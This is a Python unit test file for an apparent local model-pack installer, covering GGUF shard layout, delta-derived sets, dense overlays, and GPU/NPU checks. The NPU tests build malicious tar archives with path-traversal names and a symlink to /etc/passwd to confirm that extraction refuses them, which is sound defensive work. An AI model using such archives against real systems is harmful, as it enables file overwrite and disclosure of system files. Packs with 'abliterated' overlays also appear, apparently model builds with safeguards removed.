            m["files"]["abl"]["sha256"] = "0" * 64  # another result than pinned: refused, nothing left of it
            with self.assertRaises(layout.LayoutError):
                layout.lay(m, "q", models, [have], trust_size=False, abliterated=True, fetch=None)
            self.assertFalse(os.path.exists(os.path.join(models, "derived", "q-abliterated-overlay.gguf")))
            bad = [("with", "xor_all"), ("patch", "nope"), ("key", "abl"), ("mode", 7)]
            for k, v in bad:
                mm = json.loads(json.dumps(m))
                mm["files"]["abl"]["derive"][k] = v
                with self.assertRaises(manifest.ManifestError, msg=f"derive {k} {v!r}"):
                    manifest.check(mm)
            mm = json.loads(json.dumps(m))
            mm["files"]["abl"]["repo"] = "h/p"  # derived, not downloaded: no repo
            with self.assertRaises(manifest.ManifestError):
                manifest.check(mm)

    def test_q5k_dense_overlay(self):
        with tempfile.TemporaryDirectory() as d:
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shard = os.path.join(have, "m-00001-of-00001.gguf")
            q5k = os.path.join(have, "dense-q5k.gguf")
            abl = os.path.join(have, "abl.gguf")
            put(shard, b"model-shard")
            put(q5k, b"q5k-dense-overlay")
            put(abl, b"abliterated-overlay")
            m = {
                "version": 1, "rig": RIG_PIN,
                "files": {"s1": entry(shard), "dq": entry(q5k), "ab": entry(abl)},
                "packs": {
                    "p": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                          "overlay": "ab", "dense_q5k": "dq", "rig": ROW, "settings": {}},
                    "plain": {"title": "t2", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                              "overlay": None, "rig": dict(ROW, id="t2"), "settings": {}},
                },
            }
            manifest.check(m)
            # needed() includes static dense_q5k only when q5k_dense=True without abliterated/calib
            self.assertEqual(osmos_install.needed(m, ["p"], False, q5k_dense=False), ["s1"])
            self.assertEqual(osmos_install.needed(m, ["p"], False, q5k_dense=True), ["s1", "dq"])
            self.assertEqual(osmos_install.needed(m, ["p"], True, q5k_dense=True), ["s1", "ab"])
            self.assertEqual(osmos_install.needed(m, ["plain"], False, q5k_dense=True), ["s1"])
            # q5k_dense_ask accepts engine-wide --q5k-dense on any pack and alongside --abliterated; refuses --q8-dense combo
            osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--q5k-dense"]))
            osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["plain", "--q5k-dense"]))
            osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--q5k-dense", "--abliterated"]))
            with self.assertRaises(SystemExit):
                osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--q5k-dense", "--q8-dense"]))
            # layout.lay links the static Q5_K overlay when present without --abliterated/--calib
            cfg = layout.read_config(layout.lay(m, "p", models, [have], trust_size=False, abliterated=False,
                                                fetch=None, q5k_dense=True))
            self.assertEqual(cfg["overlay"], os.path.join(models, "p", "dense-q5k.gguf"))
            self.assertEqual(sha(cfg["overlay"]), sha(q5k))
            self.assertNotIn("dense_quant", cfg)
            # Engine-wide dynamic dense_quant works on packs without a static overlay and alongside --abliterated
            cfg_plain = layout.read_config(layout.lay(m, "plain", models, [have], trust_size=False, abliterated=False,
                                                      fetch=None, q5k_dense=True))
            self.assertEqual(cfg_plain["dense_quant"], "q5k")
            self.assertNotIn("overlay", cfg_plain)
            cfg_combo = layout.read_config(layout.lay(m, "p", models, [have], trust_size=False, abliterated=True,
                                                      fetch=None, q5k_dense=True))
            self.assertEqual(cfg_combo["overlay"], os.path.join(models, "p", "abl.gguf"))
            self.assertEqual(cfg_combo["dense_quant"], "q5k")
            # --calib forces engine-wide dynamic dense_quant and writes absolute path; refuses missing file or no mode
            cal = os.path.join(d, "imatrix.gguf")
            put(cal, b"imatrix-bytes")
            self.assertEqual(osmos_install.needed(m, ["p"], False, q5k_dense=True, calib=cal), ["s1"])
            osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--q5k-dense", "--calib", cal]))
            with self.assertRaises(SystemExit):
                osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--calib", cal]))
            with self.assertRaises(SystemExit):
                osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--q5k-dense", "--calib", cal + ".missing"]))
            cfg_cal = layout.read_config(layout.lay(m, "p", models, [have], trust_size=False, abliterated=False,
                                                    fetch=None, q5k_dense=True, calib=cal))
            self.assertEqual(cfg_cal["dense_quant"], "q5k")
            self.assertEqual(cfg_cal["calib"], os.path.abspath(cal))
            self.assertNotIn("overlay", cfg_cal)
            with self.assertRaises(layout.LayoutError):
                layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None, calib=cal)
            with self.assertRaises(layout.LayoutError):
                layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None,
                           q5k_dense=True, calib=cal + ".missing")

    def test_q8_dense_overlay(self):
        with tempfile.TemporaryDirectory() as d:
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shard = os.path.join(have, "m5-00001-of-00001.gguf")
            q8 = os.path.join(have, "m5-nano-dense-q8.gguf")
            q5k = os.path.join(have, "dense-q5k.gguf")
            put(shard, b"m5-model-shard")
            put(q8, b"q8-dense-overlay")
            put(q5k, b"q5k-dense-overlay")
            m = {
                "version": 1, "rig": RIG_PIN,
                "files": {"s1": entry(shard), "dq8": entry(q8), "dq5": entry(q5k)},
                "packs": {
                    "p": {"title": "m5", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                          "drafter_kind": "inline", "overlay": None, "dense_q8": "dq8", "dense_q5k": "dq5",
                          "rig": ROW, "settings": {}},
                    "plain": {"title": "t2", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                              "overlay": None, "rig": dict(ROW, id="t2"), "settings": {}},
                },
            }
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["p"], False, q8_dense=False), ["s1"])
            self.assertEqual(osmos_install.needed(m, ["p"], False, q8_dense=True), ["s1", "dq8"])
            osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--q8-dense"]))
            osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["plain", "--q8-dense"]))
            with self.assertRaises(SystemExit):
                osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--q8-dense", "--q5k-dense"]))
            cfg = layout.read_config(layout.lay(m, "p", models, [have], trust_size=False, abliterated=False,
                                                fetch=None, q8_dense=True))
            self.assertEqual(cfg["overlay"], os.path.join(models, "p", "m5-nano-dense-q8.gguf"))
            self.assertEqual(sha(cfg["overlay"]), sha(q8))
            cfg_plain = layout.read_config(layout.lay(m, "plain", models, [have], trust_size=False, abliterated=False,
                                                      fetch=None, q8_dense=True))
            self.assertEqual(cfg_plain["dense_quant"], "q8")
            self.assertNotIn("overlay", cfg_plain)
            with self.assertRaises(layout.LayoutError):
                layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None,
                           q5k_dense=True, q8_dense=True)


class DerivedSet(unittest.TestCase):
    """a pack's shards made from a published base set and a delta (gguf_assemble), each pinned by its SHA-256"""

    def setup(self, d):
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "convert"))
        import gguf_assemble as A
        import gguf_delta as D
        have, models = os.path.join(d, "have"), os.path.join(d, "models")
        os.makedirs(have)
        mk = Assemble().gguf
        a, c = os.urandom(256), os.urandom(4096 * 2 + 64)
        mk(f"{have}/b-00001-of-00002.gguf", [("a", [64], 0, a)])
        mk(f"{have}/b-00002-of-00002.gguf", [("c", [len(c) // 4], 0, c)])
        os.makedirs(f"{d}/t")  # the target: c changed, its own name
        name = struct.pack("<Q", 12) + b"general.name" + struct.pack("<IQ", 8, 3) + b"evo"
        mk(f"{d}/t/t-00001-of-00002.gguf", [("a", [64], 0, a)], extra_kv=name, n_extra=1)
        mk(f"{d}/t/t-00002-of-00002.gguf", [("c", [len(c) // 4], 0, os.urandom(len(c)))])
        delta = f"{have}/delta.gguf"
        D.main.__globals__["sys"].argv = ["x", f"{d}/t/t-00001-of-00002.gguf", f"{have}/b-00001-of-00002.gguf", delta]
        D.main()
        os.makedirs(f"{d}/made")
        made = A.assemble([f"{have}/b-00001-of-00002.gguf", f"{have}/b-00002-of-00002.gguf"],
                          [f"{d}/made/e-00001-of-00002.gguf", f"{d}/made/e-00002-of-00002.gguf"], [delta], log=lambda m: None)
        derived = lambda k, p: {"derive": {"with": "gguf_assemble", "base": ["b1", "b2"], "delta": "delta", "shard": k},  # noqa: E731
                                "path": os.path.basename(p), "bytes": os.path.getsize(p), "sha256": sha(p)}
        m = {"version": 1, "rig": RIG_PIN,
             "files": {"b1": entry(f"{have}/b-00001-of-00002.gguf"), "b2": entry(f"{have}/b-00002-of-00002.gguf"),
                       "delta": entry(delta, repo="o/evo"), "e1": derived(1, made[0]), "e2": derived(2, made[1])},
             "packs": {"e": {"title": "t", "shards": ["e1", "e2"], "table": None, "picks": None, "drafter": [],
                             "overlay": None, "rig": ROW, "settings": {}}}}
        return have, models, m, made

    def test_delta_in_parts(self):
        """a delta published in parts (a file past the hub's size, split): its parts' tensors and metadata together
        make the set the whole delta makes, byte for byte"""
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "convert"))
        import gguf_assemble as A
        import gguf_delta as D
        with tempfile.TemporaryDirectory() as d:
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            mk = Assemble().gguf
            a, c = os.urandom(256), os.urandom(4096 * 2 + 64)
            a2, c2 = os.urandom(len(a)), os.urandom(len(c))
            mk(f"{have}/b-00001-of-00002.gguf", [("a", [64], 0, a)])
            mk(f"{have}/b-00002-of-00002.gguf", [("c", [len(c) // 4], 0, c)])
            name = struct.pack("<Q", 12) + b"general.name" + struct.pack("<IQ", 8, 3) + b"evo"

            def delta(tag, ta, tc):  # the target's shards with these values, its delta on the base
                os.makedirs(f"{d}/{tag}")
                mk(f"{d}/{tag}/t-00001-of-00002.gguf", [("a", [64], 0, ta)], extra_kv=name, n_extra=1)
                mk(f"{d}/{tag}/t-00002-of-00002.gguf", [("c", [len(c) // 4], 0, tc)])
                D.main.__globals__["sys"].argv = ["x", f"{d}/{tag}/t-00001-of-00002.gguf",
                                                  f"{have}/b-00001-of-00002.gguf", f"{have}/{tag}.gguf"]
                D.main()
                return f"{have}/{tag}.gguf"
            whole, p1, p2 = delta("whole", a2, c2), delta("p1", a2, c), delta("p2", a, c2)
            base = [f"{have}/b-00001-of-00002.gguf", f"{have}/b-00002-of-00002.gguf"]
            os.makedirs(f"{d}/made")
            made = A.assemble(base, [f"{d}/made/e-00001-of-00002.gguf", f"{d}/made/e-00002-of-00002.gguf"], [whole],
                              log=lambda m: None)
            derived = lambda k, p: {"derive": {"with": "gguf_assemble", "base": ["b1", "b2"],  # noqa: E731
                                               "delta": ["d1", "d2"], "shard": k},
                                    "path": os.path.basename(p), "bytes": os.path.getsize(p), "sha256": sha(p)}
            m = {"version": 1, "rig": RIG_PIN,
                 "files": {"b1": entry(base[0]), "b2": entry(base[1]), "d1": entry(p1, repo="o/evo"),
                           "d2": entry(p2, repo="o/evo"), "e1": derived(1, made[0]), "e2": derived(2, made[1])},
                 "packs": {"e": {"title": "t", "shards": ["e1", "e2"], "table": None, "picks": None, "drafter": [],
                                 "overlay": None, "rig": ROW, "settings": {}}}}
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["e"], False), ["b1", "b2", "d1", "d2"])
            cfg = layout.read_config(layout.lay(m, "e", models, [have], trust_size=False, abliterated=False, fetch=None))
            self.assertEqual(sha(cfg["model"]), sha(made[0]))
            self.assertEqual(sha(os.path.join(models, "e", "e-00002-of-00002.gguf")), sha(made[1]))

    def test_laid(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made = self.setup(d)
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["e"], False), ["b1", "b2", "delta"])  # the inputs, never the made
            cfg = layout.read_config(layout.lay(m, "e", models, [have], trust_size=False, abliterated=False, fetch=None))
            self.assertEqual(sha(cfg["model"]), sha(made[0]))
            self.assertEqual(sha(os.path.join(models, "e", "e-00002-of-00002.gguf")), sha(made[1]))

    def test_plan_checks_made_as_the_layout_does(self):
        """0.9.2: a made file of its size but other bytes (a stale make, no stamp): not made for the plan either - its
        inputs planned, not fetched unplanned when the layout refuses it"""
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made = self.setup(d)
            layout.lay(m, "e", models, [have], trust_size=False, abliterated=False, fetch=None)  # makes it
            is_made = lambda fid: layout.made(m, fid, models, [])  # noqa: E731
            self.assertEqual(osmos_install.needed(m, ["e"], False, is_made), [])
            p = os.path.join(models, "derived", m["files"]["e2"]["path"])
            with open(p, "r+b") as f:  # the same size, its last byte another
                f.seek(-1, 2)
                last = f.read(1)
                f.seek(-1, 2)
                f.write(bytes([last[0] ^ 0xFF]))
            os.remove(p + userfiles.MADE_STAMP)
            getattr(userfiles, "_SEEN", {}).clear()
            self.assertEqual(osmos_install.needed(m, ["e"], False, is_made), ["b1", "b2", "delta"])

    def test_trust_size_takes_made_set_by_bytes(self):
        """a set made before: --trust-size takes it again by its bytes and its stamp (the pinned SHA-256 it was made
        against), as it does a downloaded shard - not hashed. (no --have dirs: a file of its size there is hashed -
        test_trust_size_hashes_have_dirs)"""
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made = self.setup(d)
            layout.lay(m, "e", models, [have], trust_size=False, abliterated=False, fetch=None)  # makes it
            with mock.patch.object(userfiles, "TRUST_FROM", 0), \
                    mock.patch.object(userfiles, "_sha256", side_effect=AssertionError("hashed")):
                cfg = layout.read_config(layout.lay(m, "e", models, [], trust_size=True, abliterated=False, fetch=None))
                with self.assertRaises(AssertionError):  # without the flag: hashed, as before
                    layout.lay(m, "e", models, [], trust_size=False, abliterated=False, fetch=None)
            self.assertEqual(sha(cfg["model"]), sha(made[0]))

    def test_trust_size_refuses_a_stale_made_set(self):
        """a made file whose stamp is not the pack's pinned SHA-256 (made by an older recipe of the same size): hashed
        under --trust-size too, not taken by its bytes"""
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made = self.setup(d)
            layout.lay(m, "e", models, [have], trust_size=False, abliterated=False, fetch=None)  # makes it, stamped
            for k in ("e1", "e2"):
                with open(os.path.join(models, "derived", m["files"][k]["path"]) + userfiles.MADE_STAMP, "w") as f:
                    f.write("0" * 64)
            with mock.patch.object(userfiles, "TRUST_FROM", 0), \
                    mock.patch.object(userfiles, "_sha256", side_effect=AssertionError("hashed")):
                with self.assertRaises(AssertionError):
                    layout.lay(m, "e", models, [have], trust_size=True, abliterated=False, fetch=None)

    def test_trust_size_never_lays_a_same_size_base(self):
        """a --have dir holding the base set, a base shard the size of the made one (only its values changed):
        --trust-size lays the made shard, never the base's by its bytes"""
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made = self.setup(d)
            self.assertEqual(os.path.getsize(os.path.join(have, "b-00002-of-00002.gguf")), os.path.getsize(made[1]))
            with mock.patch.object(userfiles, "TRUST_FROM", 0):  # (the files large enough to be taken by bytes)
                layout.lay(m, "e", models, [have], trust_size=True, abliterated=False, fetch=None)
            self.assertEqual(sha(os.path.join(models, "e", "e-00002-of-00002.gguf")), sha(made[1]))

    def test_trust_size_hashes_have_dirs(self):
        """a file of a made file's size in a --have dir: hashed under --trust-size (never checked by this installer)"""
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made = self.setup(d)
            for p in made:
                shutil.copy(p, os.path.join(have, os.path.basename(p)))
            with mock.patch.object(userfiles, "TRUST_FROM", 0), \
                    mock.patch.object(userfiles, "_sha256", side_effect=AssertionError("hashed")):
                with self.assertRaises(AssertionError):
                    layout.lay(m, "e", models, [have], trust_size=True, abliterated=False, fetch=None)

    def test_refused(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, m, _ = self.setup(d)
            m["files"]["e2"]["sha256"] = "0" * 64  # one file of the set not as pinned: refused, none of the set left
            with self.assertRaises(layout.LayoutError):
                layout.lay(m, "e", models, [have], trust_size=False, abliterated=False, fetch=None)
            self.assertEqual(os.listdir(os.path.join(models, "derived")), [])
            for k, v in (("shard", 3), ("shard", 0), ("delta", "e1"), ("base", ["b1", "nope"]), ("base", [])):
                mm = json.loads(json.dumps(m))
                mm["files"]["e1"]["derive"][k] = v
                with self.assertRaises(manifest.ManifestError, msg=f"derive {k} {v!r}"):
                    manifest.check(mm)


class DerivedChain(unittest.TestCase):
    """a patch on a derived set (0.8.0: evo-A's layers 10-19 gate / up on evo-A's shards): made from the made set and
    its own delta; an install that has the made set fetches the patch alone"""

    def setup(self, d):
        import gguf_assemble as A
        import gguf_delta as D
        have, models, m, made = DerivedSet().setup(d)
        os.makedirs(f"{d}/t2")  # the patched target: a changed again
        mk = Assemble().gguf
        mk(f"{d}/t2/t2-00001-of-00002.gguf", [("a", [64], 0, os.urandom(256))])
        shutil.copy(made[1], f"{d}/t2/t2-00002-of-00002.gguf")
        patch = f"{have}/patch.gguf"
        D.main.__globals__["sys"].argv = ["x", f"{d}/t2/t2-00001-of-00002.gguf", made[0], patch]
        D.main()
        os.makedirs(f"{d}/made2")
        made2 = A.assemble(made, [f"{d}/made2/f-00001-of-00002.gguf", f"{d}/made2/f-00002-of-00002.gguf"], [patch],
                           log=lambda m: None)
        for k, p in ((1, made2[0]), (2, made2[1])):
            m["files"][f"f{k}"] = {"derive": {"with": "gguf_assemble", "base": ["e1", "e2"], "delta": "patch", "shard": k},
                                   "path": os.path.basename(p), "bytes": os.path.getsize(p), "sha256": sha(p)}
        m["files"]["patch"] = entry(patch, repo="o/evo")
        m["packs"]["f"] = dict(m["packs"]["e"], shards=["f1", "f2"], rig=dict(m["packs"]["e"]["rig"], id="f"))
        return have, models, m, made, made2

    def test_laid(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made, made2 = self.setup(d)
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["f"], False), ["b1", "b2", "delta", "patch"])  # a fresh install
            cfg = layout.read_config(layout.lay(m, "f", models, [have], trust_size=False, abliterated=False, fetch=None))
            self.assertEqual(sha(cfg["model"]), sha(made2[0]))
            self.assertEqual(sha(os.path.join(models, "f", "f-00002-of-00002.gguf")), sha(made2[1]))
            mk = lambda fid: layout.made(m, fid, models, [])  # noqa: E731  (evo-A made: the patch alone fetched)
            self.assertEqual(osmos_install.needed(m, ["f"], False, mk), [])
            os.remove(os.path.join(models, "derived", m["files"]["f1"]["path"]))
            os.remove(os.path.join(models, "derived", m["files"]["f2"]["path"]))
            self.assertEqual(osmos_install.needed(m, ["f"], False, mk), ["patch"])

    def test_refused(self):
        with tempfile.TemporaryDirectory() as d:
            _, _, m, _, _ = self.setup(d)
            for k, v in (("delta", "e1"), ("base", ["f1", "e2"]), ("base", ["e1", "nope"])):
                mm = json.loads(json.dumps(m))
                mm["files"]["f1"]["derive"][k] = v  # a derived delta, itself as a base, an unknown base: refused
                with self.assertRaises(manifest.ManifestError, msg=f"derive {k} {v!r}"):
                    manifest.check(mm)


class Host(unittest.TestCase):
    def test_gpu_memory_by_the_pack(self):
        """the GPU's mappable memory against the packs': below a pack's measured start refused (ttm's line to raise
        it), under GPU_GIB_MEASURED a pass with its cost named, a pack never measured below it the old refusal"""
        with tempfile.TemporaryDirectory() as d:
            limit = os.path.join(d, "pages_limit")
            def at(gib, need):
                with open(limit, "w") as f:
                    f.write(str(int(gib * (1 << 30) // host.PAGE)))
                return host.gpu_memory(need, limit)
            ok, why = at(32, 40)
            self.assertFalse(ok)
            self.assertIn("pages_limit=", why)                            # how to raise it, at the pack's need
            self.assertIn(str(40 * (1 << 30) // host.PAGE), why)
            ok, why = at(48, 40)
            self.assertTrue(ok)
            self.assertIn("slower", why)                                  # under the measured: said, not refused
            ok, why = at(120, 40)
            self.assertTrue(ok)
            self.assertNotIn("slower", why)
            self.assertFalse(at(64, None)[0])                             # a pack never measured: GPU_GIB_MEASURED
            self.assertTrue(at(host.GPU_GIB_MEASURED, None)[0])
            self.assertFalse(host.gpu_memory(40, os.path.join(d, "none"))[0])  # unreadable: refused

    def test_pack_gpu_gib(self):
        """osmos_install's need: the largest of the packs' gpu_gib, an unmeasured pack GPU_GIB_MEASURED"""
        m = {"packs": {"a": {"gpu_gib": 23}, "b": {"gpu_gib": 7}, "c": {}}}
        self.assertEqual(osmos_install.gpu_need(m, ["a", "b"]), 23)
        self.assertEqual(osmos_install.gpu_need(m, ["b"]), 7)
        self.assertEqual(osmos_install.gpu_need(m, ["b", "c"]), host.GPU_GIB_MEASURED)

    def test_manifest_gpu_gib(self):
        """the shipped manifest's gpu_gib each a measured start under GPU_GIB_MEASURED; a bad one refused"""
        m = manifest.load(os.path.join(os.path.dirname(os.path.abspath(__file__)), "packs.json"))
        self.assertEqual(m["packs"]["inkling-2-mini"]["gpu_gib"], 10)  # (0.13.0: its smallest build, experts streamed)
        self.assertEqual(m["packs"]["inkling-2-mini-liberated"]["gpu_gib"], 10)  # (0.20.1: 8.63 GiB smallest build)
        self.assertEqual(m["packs"]["inkling-2-mini-liberated-s"]["gpu_gib"], 7)  # (0.20.1: 5.99 GiB smallest build)
        for bad in (0, -1, "23", host.GPU_GIB_MEASURED + 1):
            b = json.loads(json.dumps(m))
            b["packs"]["inkling-2-mini"]["gpu_gib"] = bad
            with self.assertRaises(manifest.ManifestError) as e:
                manifest.check(b)
            self.assertIn("gpu_gib", str(e.exception))

    def test_tools_named_before_anything_runs(self):
        have = {"git", "make", "gcc", "hipcc", "hf"}
        which = lambda n: f"/usr/bin/{n}" if n in have else None          # noqa: E731
        rocm = lambda p: p == "/opt/rocm/bin/hipcc"                       # noqa: E731
        self.assertTrue(host.tools(True, True, which, rocm)[0])
        have.discard("hf")
        ok, why = host.tools(True, True, which, rocm)
        self.assertFalse(ok)
        self.assertIn("hf", why)                                         # a download needs it: named first
        self.assertTrue(host.tools(False, True, which, rocm)[0])         # every file the user's: not needed
        # hipcc where the Makefile runs it ($ROCM/bin/hipcc, ROCM /opt/rocm by default) - not anywhere on PATH
        # (0.7.1: PATH's passed the check, then make ran /opt/rocm's and failed)
        ok, why = host.tools(False, True, which, lambda p: False)
        self.assertFalse(ok)
        self.assertIn("hipcc", why)
        self.assertTrue(host.tools(False, True, which, lambda p: p == "/x/rocm/bin/hipcc", rocm_dir="/x/rocm")[0])
        self.assertTrue(host.tools(False, False, which, lambda p: False)[0])  # --no-build: no build tools


def npu_tar(path, members=None):
    """a kernels tarball as the release ships one: a directory a format and kind, each final.xclbin and insts.bin"""
    with tarfile.open(path, "w") as t:
        for name, data in (members or [("iq2xxs/final.xclbin", b"x" * 100), ("iq2xxs/insts.bin", b"i" * 40),
                                       ("iq2xxs-down/final.xclbin", b"y" * 90), ("iq2xxs-down/insts.bin", b"j" * 30)]):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, __import__("io").BytesIO(data))


def release(path, tag="v0.7.0"):
    return {"release": tag, "path": os.path.basename(path), "bytes": os.path.getsize(path), "sha256": sha(path)}


class Npu(unittest.TestCase):
    """0.7.0's NPU: its kernels a release asset (a tag of osmos's own, pinned by bytes and SHA-256), a pack's npu the
    tarball's id; --npu unpacks them into the pack's npu/ and osmos.json names it; the host's NPU found by its device,
    XRT's library and its headers"""

    def pack(self, d, members=None):
        have = os.path.join(d, "have")
        os.makedirs(have, exist_ok=True)
        s1 = os.path.join(have, "M-00001-of-00001.gguf")
        gguf(s1, 1, 1, b"w" * 500)
        tar = os.path.join(have, "osmos-npu.tar")
        npu_tar(tar, members)
        m = {"version": 1, "rig": RIG_PIN, "files": {"s1": entry(s1), "k": release(tar)},
             "packs": {"p": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                             "overlay": None, "npu": "k", "rig": ROW, "settings": {}},
                       "q": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                             "overlay": None, "rig": dict(ROW, id="t2"), "settings": {}}}}
        return m, have

    def test_manifest(self):
        with tempfile.TemporaryDirectory() as d:
            m, _ = self.pack(d)
            manifest.check(m)
            for change, needle in ((lambda m: m["files"]["k"].update(release="main"), "release"),  # a tag, not a branch
                                   (lambda m: m["files"]["k"].update(repo="r/a"), "release"),     # one source, not two
                                   (lambda m: m["packs"]["p"].update(npu="s1"), "npu"),           # a release asset
                                   (lambda m: m["packs"]["p"].update(npu="nope"), "npu")):
                bad = json.loads(json.dumps(m))
                change(bad)
                with self.assertRaises(manifest.ManifestError) as e:
                    manifest.check(bad)
                self.assertIn(needle, str(e.exception))

    def test_laid(self):
        with tempfile.TemporaryDirectory() as d:
            m, have = self.pack(d)
            models = os.path.join(d, "models")
            out = layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None, npu=True)
            cfg = layout.read_config(out)
            self.assertEqual(cfg["npu"], os.path.join(models, "p", "npu"))
            for k in ("iq2xxs", "iq2xxs-down"):
                for f in ("final.xclbin", "insts.bin"):
                    self.assertTrue(os.path.isfile(os.path.join(cfg["npu"], k, f)))
            cfg = layout.read_config(layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None))
            self.assertNotIn("npu", cfg)                                         # not asked: the GPU alone

    def test_refused(self):
        with tempfile.TemporaryDirectory() as d:
            m, have = self.pack(d)
            with self.assertRaises(layout.LayoutError) as e:                       # a pack without kernels
                layout.lay(m, "q", os.path.join(d, "models"), [have], False, False, None, npu=True)
            self.assertIn("npu", str(e.exception))
        for members in ([("../escape", b"x")], [("/abs/x", b"x")], [("iq2xxs/../../x", b"x")]):
            with tempfile.TemporaryDirectory() as d:
                m, have = self.pack(d, members)
                with self.assertRaises(layout.LayoutError):
                    layout.lay(m, "p", os.path.join(d, "models"), [have], False, False, None, npu=True)
                self.assertFalse(os.path.exists(os.path.join(d, "escape")))
        with tempfile.TemporaryDirectory() as d:                                  # a link in it: refused
            have = os.path.join(d, "have")
            os.makedirs(have)
            tar = os.path.join(have, "osmos-npu.tar")
            with tarfile.open(tar, "w") as t:
                info = tarfile.TarInfo("iq2xxs/final.xclbin")
                info.type, info.linkname = tarfile.SYMTYPE, "/etc/passwd"
                t.addfile(info)
            s1 = os.path.join(have, "M-00001-of-00001.gguf")
            gguf(s1, 1, 1, b"w" * 500)
            m = {"version": 1, "rig": RIG_PIN, "files": {"s1": entry(s1), "k": release(tar)},
                 "packs": {"p": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                                 "overlay": None, "npu": "k", "rig": ROW, "settings": {}}}}
            with self.assertRaises(layout.LayoutError):
                layout.lay(m, "p", os.path.join(d, "models"), [have], False, False, None, npu=True)

    def test_host(self):
        root = tempfile.mkdtemp()
        accel, lib, hdr = os.path.join(root, "accel0"), os.path.join(root, "libxrt_coreutil.so.2"), os.path.join(root, "xrt_kernel.h")
        for p in (accel, lib, hdr):
            put(p, b"")
        ok, why = host.npu([accel], [lib], hdr)
        self.assertTrue(ok, why)
        for devs, libs, h, needle in (([], [lib], hdr, "NPU"), ([accel], [], hdr, "XRT"),
                                      ([accel], [lib], os.path.join(root, "none.h"), "libxrt-dev")):
            ok, why = host.npu(devs, libs, h)
            self.assertFalse(ok, why)
            self.assertIn(needle, why)


class Gpu(unittest.TestCase):
    """the GPU found by its PCI ids in sysfs (no ROCm needed: issue #25 - rocminfo's probe hung on a box without one)"""

    def tree(self, devices):
        root = tempfile.mkdtemp()
        os.makedirs(os.path.join(root, "bus", "pci", "devices"))
        for i, (vendor, device) in enumerate(devices):
            d = os.path.join(root, "bus", "pci", "devices", f"0000:c{i}:00.0")
            os.mkdir(d)
            for name, v in (("vendor", vendor), ("device", device)):
                with open(os.path.join(d, name), "w") as f:
                    f.write(v + "\n")
        return root

    def test_found(self):
        ok, why = host.gpu(self.tree([("0x8086", "0x1234"), ("0x1002", "0x1586")]))
        self.assertTrue(ok, why)
        self.assertIn("gfx1151", why)

    def test_refused(self):
        for devices, needle in (([("0x1002", "0x744c")], "1002:744c"),  # a discrete Radeon: named, refused
                                ([("0x10de", "0x2684")], "no AMD GPU"), ([], "no AMD GPU")):
            ok, why = host.gpu(self.tree(devices))
            self.assertFalse(ok, why)
            self.assertIn(needle, why)
        ok, why = host.gpu("/nonexistent")
        self.assertFalse(ok)
        self.assertIn("sysfs", why)


class Assemble(unittest.TestCase):
    """tools/convert/gguf_assemble.py: a GGUF set with tensors replaced - the others' bytes and their offset modulo a
    block kept (clones where the filesystem has them), a shard with nothing replaced linked"""

    def gguf(self, path, tensors, extra_kv=b"", n_extra=0):
        def s(x):
            b = x.encode()
            return struct.pack("<Q", len(b)) + b
        kv = s("general.alignment") + struct.pack("<II", 4, 32) + extra_kv
        info, data, off = b"", b"", 0
        for name, dims, ty, raw in tensors:
            info += s(name) + struct.pack("<I", len(dims)) + struct.pack(f"<{len(dims)}Q", *dims) + struct.pack("<IQ", ty, off)
            data += raw + b"\0" * ((-len(raw)) % 32)
            off += len(raw) + (-len(raw)) % 32
        hd = b"GGUF" + struct.pack("<IQQ", 3, len(tensors), 1 + n_extra) + kv + info
        with open(path, "wb") as f:
            f.write(hd + b"\0" * ((-len(hd)) % 32) + data)

    def test_assemble(self):
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "convert"))
        import gguf_assemble as A
        d = tempfile.mkdtemp()
        big = os.urandom(3 * 4096 + 100)  # F32 [(3 * 4096 + 100) / 4]: whole blocks and edges
        a = os.urandom(64 * 4)
        self.gguf(f"{d}/m-00001-of-00002.gguf", [("a", [64], 0, a), ("big", [len(big) // 4], 0, big)])
        self.gguf(f"{d}/m-00002-of-00002.gguf", [("c", [64], 0, os.urandom(256))])
